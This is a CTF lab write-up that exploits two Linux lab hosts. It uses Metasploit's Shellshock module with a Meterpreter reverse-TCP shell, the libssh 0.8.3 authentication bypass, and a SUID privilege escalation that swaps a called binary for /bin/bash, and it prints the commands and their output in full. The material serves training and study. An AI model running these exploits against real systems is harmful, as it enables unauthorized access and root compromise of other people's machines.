# Host & Network Penetration Testing: System-Host Based Attacks CTF 2

System/host-based attacks target the underlying operating system or individual hosts within a network to compromise their security. These attacks exploit vulnerabilities in the system's configuration, software, or hardware to gain unauthorized access, escalate privileges, or disrupt the normal functioning of the host. Common techniques include exploiting unpatched software vulnerabilities, misconfigurations, weak passwords, and malware infections. Attackers may attempt to gain root or administrator privileges to manipulate or steal sensitive data, install backdoors, or cause system crashes. System/host-based attacks can lead to significant breaches if not detected and mitigated promptly, making it essential for organizations to regularly update software, implement strong security policies, and monitor for suspicious activity to protect their systems from these threats.

This lab is designed to test your knowledge and skills in performing system/host-based attacks on Linux targets and identifying hidden information on a target machine.

## Lab Environment

In this lab environment, you will be provided with GUI access to a Kali Linux machine. Two machines are accessible at http://target1.ine.local and http://target2.ine.local.

Objective: Perform system/host-based attacks on the target and capture all the flags hidden within the environment.

Flags to Capture:

- Flag 1: Check the root ('/') directory for a file that might hold the key to the first flag on target1.ine.local.
- Flag 2: In the server's root directory, there might be something hidden. Explore '/opt/apache/htdocs/' carefully to find the next flag on target1.ine.local.
- Flag 3: Investigate the user's home directory and consider using 'libssh_auth_bypass' to uncover the flag on target2.ine.local.
- Flag 4: The most restricted areas often hold the most valuable secrets. Look into the '/root' directory to find the hidden flag on target2.ine.local.

## Tools

The best tools for this lab are:

- Nmap
- Burp Suite
- Metasploit Framework

## POC

## Solution

### Flag 1: Check the root ('/') directory for a file that might hold the key to the first flag on target1.ine.local.

First, perform service scan on the first target machine:

```sh
┌──(root㉿INE)-[~]
└─# nmap -Pn -sV -O -T4 target1.ine.local -oN target1_services.txt
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-10-16 14:12 IST
Nmap scan report for target1.ine.local (192.125.8.3)
Host is up (0.000049s latency).
Not shown: 999 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.6 ((Unix))
MAC Address: 02:42:C0:7D:08:03 (Unknown)
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.8
Network Distance: 1 hop

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 7.69 seconds

```

okay nothing interesting, but when we try to access through the browser:

![alt text](image.png)

looks like it could be vulnerable to shellshock exploitation. to confirm this we could utilize nmap's NSE:

```sh
┌──(root㉿INE)-[~]
└─# nmap -Pn -sV -p80 --script=http-shellshock --script-args="http-shellshock.uri=/browser.cgi" target1.ine.local
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-10-16 14:28 IST
Nmap scan report for target1.ine.local (192.125.8.3)
Host is up (0.000038s latency).

PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.6 ((Unix))
|_http-server-header: Apache/2.4.6 (Unix)
| http-shellshock: 
|   VULNERABLE:
|   HTTP Shellshock vulnerability
|     State: VULNERABLE (Exploitable)
|     IDs:  CVE:CVE-2014-6271
|       This web application might be affected by the vulnerability known
|       as Shellshock. It seems the server is executing commands injected
|       via malicious HTTP headers.
|             
|     Disclosure date: 2014-09-24
|     References:
|       https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2014-7169
|       http://www.openwall.com/lists/oss-security/2014/09/24/10
|       http://seclists.org/oss-sec/2014/q3/685
|_      https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2014-6271
MAC Address: 02:42:C0:7D:08:03 (Unknown)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 6.31 seconds
```

okay it's confirmed that the .cgi script is vulnerable. Now we could try exploiting it using msfconsole:

```sh
msf6 > use exploit/multi/http/apache_mod_cgi_bash_env_exec 
[*] No payload configured, defaulting to linux/x86/meterpreter/reverse_tcp
msf6 exploit(multi/http/apache_mod_cgi_bash_env_exec) > show options

Module options (exploit/multi/http/apache_mod_cgi_bash_env_exec):

   Name            Current Setting    Required  Description
   ----            ---------------    --------  -----------
   CMD_MAX_LENGTH  2048               yes       CMD max line length
   CVE             CVE-2014-6271      yes       CVE to check/exploit (Accepted:
                                                 CVE-2014-6271, CVE-2014-6278)
   HEADER          User-Agent         yes       HTTP header to use
   METHOD          GET                yes       HTTP method to use
   Proxies                            no        A proxy chain of format type:ho
                                                st:port[,type:host:port][...]
   RHOSTS          target1.ine.local  yes       The target host(s), see https:/
                                                /docs.metasploit.com/docs/using
                                                -metasploit/basics/using-metasp
                                                loit.html
   RPATH           /bin               yes       Target PATH for binaries used b
                                                y the CmdStager
   RPORT           80                 yes       The target port (TCP)
   SSL             false              no        Negotiate SSL/TLS for outgoing
                                                connections
   SSLCert                            no        Path to a custom SSL certificat
                                                e (default is randomly generate
                                                d)
   TARGETURI                          yes       Path to CGI script
   TIMEOUT         5                  yes       HTTP read response timeout (sec
                                                onds)
   URIPATH                            no        The URI to use for this exploit
                                                 (default is random)
   VHOST                              no        HTTP server virtual host


   When CMDSTAGER::FLAVOR is one of auto,tftp,wget,curl,fetch,lwprequest,psh_invokewebrequest,ftp_http:

   Name     Current Setting  Required  Description
   ----     ---------------  --------  -----------
   SRVHOST  0.0.0.0          yes       The local host or network interface to l
                                       isten on. This must be an address on the
                                        local machine or 0.0.0.0 to listen on a
                                       ll addresses.
   SRVPORT  8080             yes       The local port to listen on.


Payload options (linux/x86/meterpreter/reverse_tcp):

   Name   Current Setting  Required  Description
   ----   ---------------  --------  -----------
   LHOST  127.0.0.1        yes       The listen address (an interface may be sp
                                     ecified)
   LPORT  4444             yes       The listen port


Exploit target:

   Id  Name
   --  ----
   0   Linux x86



View the full module info with the info, or info -d command.

msf6 exploit(multi/http/apache_mod_cgi_bash_env_exec) > set LHOST eth1
LHOST => 192.125.8.2
msf6 exploit(multi/http/apache_mod_cgi_bash_env_exec) > set TARGETURI /browser.cgi
TARGETURI => /browser.cgi
msf6 exploit(multi/http/apache_mod_cgi_bash_env_exec) > exploit

[*] Started reverse TCP handler on 192.125.8.2:4444 
[*] Command Stager progress - 100.00% done (1092/1092 bytes)
[*] Sending stage (1017704 bytes) to 192.125.8.3
[*] Meterpreter session 1 opened (192.125.8.2:4444 -> 192.125.8.3:46870) at 2026-10-16 14:34:32 +0530

meterpreter > pwd
/opt/apache/htdocs
meterpreter > cd /
meterpreter > ls
Listing: /
==========

Mode              Size  Type  Last modified              Name
----              ----  ----  -------------              ----
100755/rwxr-xr-x  0     fil   2026-10-16 14:10:11 +0530  .dockerenv
040755/rwxr-xr-x  4096  dir   2019-12-17 20:31:30 +0530  bin
040755/rwxr-xr-x  4096  dir   2014-04-11 03:42:14 +0530  boot
040755/rwxr-xr-x  340   dir   2026-10-16 14:10:11 +0530  dev
040755/rwxr-xr-x  4096  dir   2026-10-16 14:10:11 +0530  etc
100644/rw-r--r--  39    fil   2026-10-16 14:10:11 +0530  flag.txt
040755/rwxr-xr-x  4096  dir   2014-04-11 03:42:14 +0530  home
040755/rwxr-xr-x  4096  dir   2021-12-27 11:48:46 +0530  lib
040755/rwxr-xr-x  4096  dir   2019-12-17 20:30:41 +0530  lib64
040755/rwxr-xr-x  4096  dir   2019-12-17 20:30:03 +0530  media
040755/rwxr-xr-x  4096  dir   2014-04-11 03:42:14 +0530  mnt
040755/rwxr-xr-x  4096  dir   2021-12-28 09:49:42 +0530  opt
040555/r-xr-xr-x  0     dir   2026-10-16 14:10:11 +0530  proc
040700/rwx------  4096  dir   2019-12-17 20:31:28 +0530  root
040755/rwxr-xr-x  4096  dir   2026-10-16 14:10:11 +0530  run
040755/rwxr-xr-x  4096  dir   2021-03-26 04:03:42 +0530  sbin
040755/rwxr-xr-x  4096  dir   2019-12-17 20:30:03 +0530  srv
100755/rwxr-xr-x  36    fil   2021-12-28 09:50:48 +0530  start-apache2.sh
100755/rwxr-xr-x  32    fil   2021-12-28 09:48:47 +0530  startup.sh
040555/r-xr-xr-x  0     dir   2026-10-07 21:56:29 +0530  sys
041777/rwxrwxrwx  4096  dir   2026-10-16 14:34:31 +0530  tmp
040755/rwxr-xr-x  4096  dir   2019-12-17 20:30:03 +0530  usr
040755/rwxr-xr-x  4096  dir   2019-12-17 20:31:28 +0530  var

meterpreter > cat flag.txt 
FLAG1_c14b9828cf144cdd9ee8712af9a3b05e
```

### Flag 2: In the server's root directory, there might be something hidden. Explore '/opt/apache/htdocs/' carefully to find the next flag on target1.ine.local.

just explore in the meterpreter:

```sh
meterpreter > shell
Process 99 created.
Channel 5 created.
/bin/bash -i
bash: cannot set terminal process group (28): Inappropriate ioctl for device
bash: no job control in this shell
daemon@target1:/$ cd /opt/apache
cd /opt/apache
daemon@target1:/opt/apache$ ls
ls
bin
build
cgi-bin
conf
error
htdocs
icons
include
logs
man
manual
modules
daemon@target1:/opt/apache$ cd htdocs
cd htdocs
daemon@target1:/opt/apache/htdocs$ ls -la
ls -la
total 32
drwxr-xr-x 1 root root 4096 Oct 16 08:40 .
drwxr-xr-x 1 root root 4096 Dec 28  2021 ..
-rw-r--r-- 1 root root   39 Oct 16 08:40 .flag.txt
-rwxr-xr-x 1 root root 6364 Dec 28  2021 browser.cgi
-rw-r--r-- 1 root root  517 Dec 28  2021 index.html
drwxr-xr-x 5 root root 4096 Dec 27  2021 static
daemon@target1:/opt/apache/htdocs$ cat .flag.txt
cat .flag.txt
FLAG2_3ca4cde6400a49128d7ad11fa4d3f625
```

### Flag 3: Investigate the user's home directory and consider using 'libssh_auth_bypass' to uncover the flag on target2.ine.local.

as usual do nmap scanning to find out what services are running:

```sh
┌──(root㉿INE)-[~]
└─# nmap -Pn -sV -O -T4 target2.ine.local -oN target2_services.txt
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-10-16 14:46 IST
Nmap scan report for target2.ine.local (192.125.8.4)
Host is up (0.000049s latency).
Not shown: 999 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     libssh 0.8.3 (protocol 2.0)
MAC Address: 02:42:C0:7D:08:04 (Unknown)
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.8
Network Distance: 1 hop

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 1.64 seconds
```

now we wanna enumerate what type of authentication is available on the ssh service:

```sh
┌──(root㉿INE)-[~]
└─# nmap -Pn -sV -p22 --script=ssh-auth-methods target2.ine.local    
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-10-16 14:50 IST
Nmap scan report for target2.ine.local (192.125.8.4)
Host is up (0.000039s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     libssh 0.8.3 (protocol 2.0)
| ssh-auth-methods: 
|   Supported authentication methods: 
|_    password
MAC Address: 02:42:C0:7D:08:04 (Unknown)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 0.34 seconds
```

okay it's confirmed that password login is available.

we now use `libssh_auth_bypass` to try bypassing the ssh auth using msfconsole:

```sh
msf6 > search libssh_auth

Matching Modules
================

   #  Name                                      Disclosure Date  Rank    Check  Description
   -  ----                                      ---------------  ----    -----  -----------
   0  auxiliary/scanner/ssh/libssh_auth_bypass  2018-10-16       normal  No     libssh Authentication Bypass Scanner
   1    \_ action: Execute                      .                .       .      Execute a command
   2    \_ action: Shell                        .                .       .      Spawn a shell


Interact with a module by name or index. For example info 2, use 2 or use auxiliary/scanner/ssh/libssh_auth_bypass                                                
After interacting with a module you can manually set a ACTION with set ACTION 'Shell'                                                                             

msf6 > use 0
msf6 auxiliary(scanner/ssh/libssh_auth_bypass) > show options

Module options (auxiliary/scanner/ssh/libssh_auth_bypass):

   Name           Current Setting    Required  Description
   ----           ---------------    --------  -----------
   CHECK_BANNER   true               no        Check banner for libssh
   CMD                               no        Command or alternative shell
   CreateSession  true               no        Create a new session for every s
                                               uccessful login
   RHOSTS         target2.ine.local  yes       The target host(s), see https://
                                               docs.metasploit.com/docs/using-m
                                               etasploit/basics/using-metasploi
                                               t.html
   RPORT          22                 yes       The target port
   SPAWN_PTY      false              no        Spawn a PTY
   THREADS        1                  yes       The number of concurrent threads
                                                (max one per host)


Auxiliary action:

   Name   Description
   ----   -----------
   Shell  Spawn a shell



View the full module info with the info, or info -d command.
msf6 auxiliary(scanner/ssh/libssh_auth_bypass) > set SPAWN_PTY true
SPAWN_PTY => true
msf6 auxiliary(scanner/ssh/libssh_auth_bypass) > run

[*] 192.125.8.4:22 - Attempting authentication bypass
[*] Attempting "Shell" Action, see "show actions" for more details
[*] Command shell session 5 opened (192.125.8.2:37245 -> 192.125.8.4:22) at 2026-10-16 14:58:08 +0530
[*] Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
msf6 auxiliary(scanner/ssh/libssh_auth_bypass) > sessions

Active sessions
===============

  Id  Name  Type   Information                    Connection
  --  ----  ----   -----------                    ----------
  5         shell  libssh Authentication Bypass   192.125.8.2:37245 -> 192.125.
                   Scanner (SSH-2.0-libssh_0.8.3  8.4:22 (192.125.8.4)
                   )

msf6 auxiliary(scanner/ssh/libssh_auth_bypass) > sessions 5
[*] Starting interaction with 5...


Shell Banner:
_[?2004hsh-5.2$
-----
          

sh-5.2$ ls
ls
bin   dev  home  lib64  opt   root  sbin  sys  usr
boot  etc  lib   mnt    proc  run   srv   tmp  var
sh-5.2$ cd ~
cd ~
sh-5.2$ ls
ls
flag.txt  greetings  welcome
sh-5.2$ cat flag
cat flag.txt 
FLAG3_21a1fb163cf04098a162e88c481ba31d
```

### Flag 4: The most restricted areas often hold the most valuable secrets. Look into the '/root' directory to find the hidden flag on target2.ine.local.

on the previous shell session we got the following when trying to go to `/root` page:

```sh
sh-5.2$ cd /root
cd /root
sh: cd: /root: Permission denied
sh-5.2$ whoami
whoami
user
```

we need to do some privilege escalation. so in the `/home/user` dir there are 2 files:

```sh
[user@target2 ~]$ ls -la
ls -la
total 56
drwx------ 1 user user 4096 Oct 16 08:40 .
drwxr-xr-x 1 root root 4096 Nov 14  2024 ..
-rw-r--r-- 1 user user   21 Sep 24  2024 .bash_logout
-rw-r--r-- 1 user user   57 Sep 24  2024 .bash_profile
-rw-r--r-- 1 user user  172 Sep 24  2024 .bashrc
drwxr-xr-x 2 user user 4096 Nov 14  2024 .ssh
-rw-r--r-- 1 root root   39 Oct 16 08:40 flag.txt
-rwx------ 1 root root 8296 Jun 11  2024 greetings
-rwsr-xr-x 1 root root 8344 Jun 11  2024 welcome
```

`greetings` is only executable by admin but when we see what `welcome` does, it does the following:

`setuid system` -- this sets the user privilege to become admin, then it executes `greetings`:

![alt text](image-1.png)

so what i have to do is remove greetings completely and replace it with `/bin/bash`:

```
[user@target2 ~]$ rm greetings
rm greetings
rm: remove write-protected regular file 'greetings'? y  
y
[user@target2 ~]$ ls
ls
flag.txt  welcome
[user@target2 ~]$ cp /bin/bash greetings
cp /bin/bash greetings
[user@target2 ~]$ ./greetings
./greetings
[user@target2 ~]$ ./welcomd
./welcomd
greetings: ./welcomd: No such file or directory
[user@target2 ~]$ ./welcome
./welcome
[root@target2 ~]# ls /root
ls /root
flag.txt
[root@target2 ~]# cat /root/flag.txt
cat /root/flag.txt
FLAG4_323821d8f2bb44758ed7e9a227478b4a
```